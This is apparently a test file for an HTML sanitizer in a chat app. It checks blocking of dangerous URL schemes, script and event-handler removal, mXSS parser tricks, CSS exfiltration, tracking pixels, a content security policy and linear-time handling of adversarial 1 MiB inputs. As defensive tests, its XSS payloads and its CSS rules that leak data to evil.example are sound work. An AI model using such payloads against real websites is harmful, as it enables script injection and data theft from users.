import { describe, expect, test } from "bun:test";
import {
  buildSanitizedSrcdoc,
  decodeHtmlEntities,
  extractReadablePreview,
  MAX_HTML_INPUT_BYTES,
  MAX_SANITIZED_HTML_BYTES,
  sanitizeExternalUrl,
  sanitizeHtml,
  sanitizeImageSrc,
} from "../src/html-sanitizer.js";

describe("html-sanitizer URL & entity decoding", () => {
  test("decodes decimal, hex, and named entities safely without re-escaping bugs", () => {
    expect(decodeHtmlEntities("&#106;&#x61;vascript:alert(1)")).toBe("javascript:alert(1)");
    expect(decodeHtmlEntities("&#0000106avascript:alert(1)")).toBe("javascript:alert(1)");
    expect(decodeHtmlEntities("?a=1&copy=2&amp;b=3")).toBe("?a=1&copy=2&b=3");
    expect(decodeHtmlEntities("&#99999999;")).toBe("\uFFFD");
  });

  test("blocks dangerous URI schemes including encoded/control-obfuscated variants", () => {
    const blocked = [
      "javascript:alert(1)",
      "  JaVaScRiPt:alert(1)",
      "java\tscript:alert(1)",
      "&#106;avascript:alert(1)",
      "&#x6a;&#x61;vascript:alert(1)",
      "data:text/html,<script>alert(1)</script>",
      "vbscript:msgbox(1)",
      "file:///etc/passwd",
      "tauri://localhost/index.html",
      "https://user:pass@example.com/secret",
      "//evil.example/path",
    ];
    for (const raw of blocked) {
      expect(sanitizeExternalUrl(raw)).toBeNull();
    }
    expect(sanitizeExternalUrl("https://example.com/docs?x=1#sec")).toBe("https://example.com/docs?x=1#sec");
    expect(sanitizeExternalUrl("https://example.com/my docs/report.html")).toBe("https://example.com/my%20docs/report.html");
    expect(sanitizeExternalUrl("/guide", "https://docs.example.com/home")).toBe("https://docs.example.com/guide");
    expect(sanitizeExternalUrl("mailto:team@example.com")).toBe("mailto:team@example.com");
    expect(sanitizeExternalUrl("#overview")).toBe("#overview");
  });

  test("allows only https and safe raster data images, never svg+xml or http", () => {
    expect(sanitizeImageSrc("https://cdn.example.com/chart.png")).toBe("https://cdn.example.com/chart.png");
    expect(sanitizeImageSrc("http://insecure.example.com/a.png")).toBeNull();
    expect(sanitizeImageSrc("data:image/svg+xml;base64,PHN2Zy8+")).toBeNull();
    expect(sanitizeImageSrc("data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAIAAAACCAIAAAD91JpzAAAAC0lEQVQI12NgQAYAAB8AAxB+aJkAAAAASUVORK5CYII=")).toBeTruthy();
  });
});

describe("sanitizeHtml XSS / mXSS / CSS / tracker resilience", () => {
  test("strips scripts, event handlers, iframes, embeds, objects, SVG/MathML namespaces, and DOM forms", () => {
    const dirty = `
      <div>
        <h1>Report</h1>
        <script>alert("xss")</script>
        <noscript><img src="https://example.com/x.png" onerror="alert(1)"></noscript>
        <svg onload="alert(1)"><script>alert(2)</script><circle cx="5" cy="5" r="4"/></svg>
        <math><mtext><table><mglyph><style><!--</style><img title="--><img src=x onerror=alert(1)>"></math>
        <iframe src="https://evil.example"></iframe>
        <object data="https://evil.example/a.swf"></object>
        <form action="https://evil.example"><input type="password" name="pw"><button>Submit</button><p>Readable prose</p></form>
        <img/src="https://cdn.example.com/photo.png"/onerror="alert(1)" width="200" height="100">
        <a href="javascript:alert(1)">Bad link</a>
        <a href="https://example.com/post">Good link</a>
      </div>
    `;
    const result = sanitizeHtml(dirty);
    expect(result.html).toContain("<h1>Report</h1>");
    expect(result.html).toContain("<p>Readable prose</p>");
    expect(result.html).toContain('<img src="https://cdn.example.com/photo.png" width="200" height="100" loading="lazy" decoding="async">');
    expect(result.html).toContain('<a href="https://example.com/post" target="_blank" rel="noopener noreferrer">Good link</a>');
    expect(result.html).not.toContain("<script");
    expect(result.html).not.toContain("<svg");
    expect(result.html).not.toContain("<math");
    expect(result.html).not.toContain("<iframe");
    expect(result.html).not.toContain("<object");
    expect(result.html).not.toContain("<form");
    expect(result.html).not.toContain("<input");
    expect(result.html).not.toContain("onerror");
    expect(result.html).not.toContain("onload");
    expect(result.html).not.toContain("javascript:");
  });

  test("neutralizes parser-differential bogus comments and double-escaped tags", () => {
    const dirty = `
      <!--><script>alert(1)</script>
      <!-- comment --!><img src="https://cdn.example.com/ok.png" width="40" height="40">
      <<script>alert(1)</script>
      <p title="</style><script>alert(1)</script>">Safe text</p>
    `;
    const result = sanitizeHtml(dirty);
    expect(result.html).not.toContain("<script");
    expect(result.html).toContain("Safe text");
    expect(result.html).toContain('<img src="https://cdn.example.com/ok.png"');
  });

  test("strips 1x1 and hidden tracking pixels", () => {
    const html = `
      <p>Hello</p>
      <img src="https://track.example.com/p.gif" width="1" height="1">
      <img src="https://track.example.com/z.gif" width="0" height="0">
      <img src="https://track.example.com/h.gif" style="display: none;">
      <img src="https://cdn.example.com/hero.jpg" width="600" height="400" alt="Hero">
    `;
    const result = sanitizeHtml(html);
    expect(result.html).not.toContain("track.example.com");
    expect(result.html).toContain("cdn.example.com/hero.jpg");
  });

  test("allows only safe CSS rules when allowStyleTags/allowInlineStyle are enabled and blocks breakout/exfil", () => {
    const html = `
      <style>
        @import url("https://evil.example/exfil.css");
        .card { color: #222; background: url("https://evil.example/leak"); font-size: 16px; }
        .break { color: red; } </style><script>alert(1)</script>
      </style>
      <div class="card" style="color: green; background-image: url('https://evil.example/leak'); padding: 12px;">Styled</div>
    `;
    const safe = sanitizeHtml(html, { allowStyleTags: true, allowInlineStyle: true });
    expect(safe.styles.join("\n")).toContain(".card { color: #222; font-size: 16px }");
    expect(safe.styles.join("\n")).not.toContain("@import");
    expect(safe.styles.join("\n")).not.toContain("url(");
    expect(safe.html).toContain('style="color: green; padding: 12px"');
    expect(safe.html).not.toContain("evil.example");
    expect(safe.html).not.toContain("<script");

    const stripped = sanitizeHtml(html, { allowStyleTags: false, allowInlineStyle: false });
    expect(stripped.styles).toEqual([]);
    expect(stripped.html).not.toContain("style=");
    expect(stripped.html).not.toContain("class=");
  });

  test("enforces size bounds and balances unclosed tags", () => {
    const oversized = `<div>${"<p>Paragraph segment.</p>".repeat(30_000)}</div>`;
    const res = sanitizeHtml(oversized);
    expect(res.truncated).toBe(true);
    expect(new TextEncoder().encode(res.html).length).toBeLessThanOrEqual(MAX_SANITIZED_HTML_BYTES + 64);
    expect(res.html.endsWith("</div>")).toBe(true);

    const hugeInput = `<p>${"a".repeat(MAX_HTML_INPUT_BYTES + 10_000)}</p>`;
    expect(sanitizeHtml(hugeInput).truncated).toBe(true);
  });
});

describe("extractReadablePreview & buildSanitizedSrcdoc", () => {
  test("selects article/main content, drops nav/footer/aside, resolves relative links, and strips untrusted styles", () => {
    const page = `
      <!doctype html>
      <html>
        <head>
          <title>Shipping Notes</title>
          <meta name="description" content="Release summary for v2">
          <style>body { display: none; }</style>
        </head>
        <body>
          <nav><a href="/login">Sign in</a><a href="/pricing">Pricing</a></nav>
          <aside>Sidebar ads</aside>
          <main>
            <article>
              <h1>Shipping Notes</h1>
              <p>This is a detailed engineering writeup describing how our in-app HTML reader works across desktop and web platforms cleanly without leaving TinyChat.</p>
              <p>Read the <a href="/docs/security">security model</a>.</p>
            </article>
          </main>
          <footer>Copyright 2026</footer>
        </body>
      </html>
    `;
    const preview = extractReadablePreview(page, "https://github.com/TinyCloudLabs/tinychat/issues/1");
    expect(preview.title).toBe("Shipping Notes");
    expect(preview.partial).toBe(false);
    expect(preview.html).toContain("<h1>Shipping Notes</h1>");
    expect(preview.html).toContain('href="https://github.com/docs/security"');
    expect(preview.html).not.toContain("Sign in");
    expect(preview.html).not.toContain("Sidebar ads");
    expect(preview.html).not.toContain("Copyright 2026");

    const srcdoc = buildSanitizedSrcdoc(preview.html, { title: preview.title });
    expect(srcdoc).toContain("default-src 'none'; style-src 'unsafe-inline'; img-src https: data:; script-src 'none'; connect-src 'none'; form-action 'none'; object-src 'none'; base-uri 'none';");
    expect(srcdoc).toContain('<meta name="referrer" content="no-referrer">');
    expect(srcdoc).toContain("<h1>Shipping Notes</h1>");
  });

  test("blocks CSS Images 4 functions, attribute selectors, entity tracking pixels, non-void self-closing script, and supports dark theme", () => {
    const cssAttack = `
      <style>
        .leak[data-secret^="a"] { background: image-set("https://evil.example/a.png" 1x); color: red; }
        .card {
          background-image: -webkit-image-set(url("https://evil.example/b.png") 1x);
          list-style-image: cross-fade(url("https://evil.example/c.png"), url("https://evil.example/d.png"), 50%);
          border-image: src("https://evil.example/e.png");
          content: element(#secret);
          background: https://evil.example/f.png;
          color: #333;
        }
        /*/*nested/*comment*/*/ .nested { color: blue; }
      </style>
      <div class="card" style="background-image: image-set('https://evil.example/inline.png' 1x); padding: 8px;">OK</div>
      <img src="https://track.example.com/ent.gif" width="&#49;" height="&#49;">
      <img src="https://track.example.com/ent-style.gif" style="&#100;isplay: none !important">
      <img src="https://track.example.com/op.gif" style="opacity: 0 !important">
      <img src="https://track.example.com/unitless.gif" style="width: 0; height: 0">
      <script/>alert("never-rendered")</script>
    `;
    const res = sanitizeHtml(cssAttack, { allowStyleTags: true, allowInlineStyle: true });
    const allCss = res.styles.join("\n");
    expect(allCss).not.toContain("[data-secret");
    expect(allCss).not.toContain("image-set(");
    expect(allCss).not.toContain("cross-fade(");
    expect(allCss).not.toContain("src(");
    expect(allCss).not.toContain("element(");
    expect(allCss).not.toContain("evil.example");
    expect(allCss).toContain("color: #333");
    expect(allCss).toContain(".nested { color: blue }");
    expect(res.html).toContain('style="padding: 8px"');
    expect(res.html).not.toContain("track.example.com");
    expect(res.html).not.toContain("never-rendered");

    const darkDoc = buildSanitizedSrcdoc("<p>Night</p>", { theme: "dark" });
    expect(darkDoc).toContain('<html lang="en" class="dark">');
    expect(darkDoc).toContain('<meta name="referrer" content="no-referrer">');
  });

  test("synthesizes a metadata fallback summary when static body is thin", () => {
    const spa = `
      <html>
        <head>
          <title>Issue #42 · Linear</title>
          <meta property="og:description" content="Improve HTML rendering in Feed cards and briefs.">
        </head>
        <body><div id="root"></div><script src="/bundle.js"></script></body>
      </html>
    `;
    const preview = extractReadablePreview(spa, "https://linear.app/tinycloud/issue/TC-42");
    expect(preview.partial).toBe(true);
    expect(preview.title).toBe("Issue #42 · Linear");
    expect(preview.html).toContain("Improve HTML rendering in Feed cards and briefs.");
    expect(preview.html).toContain("https://linear.app/tinycloud/issue/TC-42");
  });
});

describe("sanitizer is linear on adversarial 1 MiB inputs", () => {
  const MIB = 1 << 20;
  const rep = (unit: string, bytes: number) => unit.repeat(Math.ceil(bytes / unit.length)).slice(0, bytes);
  const half = (open: string, close: string) => rep(open, MIB / 2) + rep(close, MIB / 2);
  const shapes: Record<string, string> = {
    "many <svg> opens then stray </b> closes": half("<svg>", "</b>"),
    "nested <script> opens then stray closes": half("<script>", "</i>"),
    "nested template opens then stray closes": half("<template>", "</i>"),
    "title then svg opens then stray closes": half("<title><svg>", "</s>"),
    "nested <svg><style> opens then stray closes": half("<svg><style>", "</b>"),
    "alternating svg/b opens and closes": rep("<svg></b><svg></svg>", MIB),
    "nested article/main then stray closes": half("<article><main>", "</div>"),
    "mailto href with a 1 MiB run of @ ending in a rejected character": `<a href="mailto:${rep("@", MIB - 64)}&lt;">x</a>`,
    "img style with a 1 MiB whitespace run": `<img src="https://example.com/x.png" style="width:a${rep(" ", MIB - 128)}b">`,
    "img style with a long whitespace run before !important": `<img src="https://example.com/x.png" style="width:0${rep(" ", MIB - 128)}!important x">`,
    "img style made of unclosed comment openers": `<img src="https://example.com/x.png" style="${rep("/*a", MIB - 128)}">`,
    "p style made of unclosed comment openers": `<p style="${rep("/*a", MIB - 64)}">x</p>`,
    "empty comments": rep("<!---->", MIB),
    "bang-terminated empty comments": rep("<!----!>", MIB),
    "unterminated-looking comments closed by --!>": rep("<!--a--!>", MIB),
    "stylesheet with a million semicolon rules": `<style>${rep("a;", MIB - 16)}</style>`,
    "stylesheet with a million brace-free rules": `<style>${rep("a{color:red}", MIB - 16)}</style>`,
  };
  const options = { baseUrl: "https://example.com/", allowStyleTags: true, allowInlineStyle: true };

  for (const [name, html] of Object.entries(shapes)) {
    test(`${name}`, () => {
      const start = performance.now();
      sanitizeHtml(html, options);
      extractReadablePreview(html, "https://example.com/");
      expect(performance.now() - start).toBeLessThan(1000);
    });
  }

  test("deeply nested articles around one large text run pick the richest candidate quickly", () => {
    // The old sort comparator re-measured the whole text run for every comparison (about 2 s here).
    const html = "<article>".repeat(90) + rep("a ", MIB - 900);
    const start = performance.now();
    const preview = extractReadablePreview(html, "https://example.com/");
    expect(performance.now() - start).toBeLessThan(500);
    expect(preview.textLength).toBeGreaterThan(400_000);
  });

  test("linear rewrites keep the mailto, !important and comment rules", () => {
    for (const ok of ["mailto:a@b.c", "MAILTO:a@b", "mailto:@@@", "mailto:a@@"]) expect(sanitizeExternalUrl(ok)).toBe(ok);
    for (const bad of ["mailto:", "mailto:@", "mailto:@@", "mailto:a@", "mailto:ab", "mailto:a @b", "mailto:a@b<", "mailto:a@b'"]) {
      expect(sanitizeExternalUrl(bad)).toBeNull();
    }
    expect(sanitizeExternalUrl("mailto:a@b.c", undefined, false)).toBeNull();
    const img = (style: string) => `<img src="https://example.com/x.png" style="${style}">`;
    for (const hidden of ["display:none !important", "opacity:0   !IMPORTANT  ", "width:0px!important", "width:1px !important;height:1px"]) {
      expect(sanitizeHtml(img(hidden), { baseUrl: "https://example.com/" }).html).toBe("");
    }
    for (const kept of ["width:10px !important", "display:block ! important", "width:0 !importan"]) {
      expect(sanitizeHtml(img(kept), { baseUrl: "https://example.com/" }).html).toContain("<img");
    }
    expect(sanitizeHtml("<p>a</p><!---->b<!----!>c<!--x--!>d<!-- y -->e<!--unterminated").html).toBe("<p>a</p>bcde");
    expect(sanitizeHtml("<p>a</p><!--x-->b<!--y--!>c<!--z-->d").html).toBe("<p>a</p>bcd");
  });

  test("close tags still end only the matching dropped element", () => {
    const { html } = sanitizeHtml("<p>a</p><svg><g><svg></svg><b>hidden</b></g></svg><p>b</p><script><i>x</i></script><u>c</u>");
    expect(html).toBe("<p>a</p><p>b</p><u>c</u>");
    const nested = sanitizeHtml("<svg><svg>x</svg>y</svg><p>z</p>");
    expect(nested.html).toBe("<p>z</p>");
    const stray = sanitizeHtml("<svg></b>q</b></svg><p>z</p>");
    expect(stray.html).toBe("<p>z</p>");
  });
});
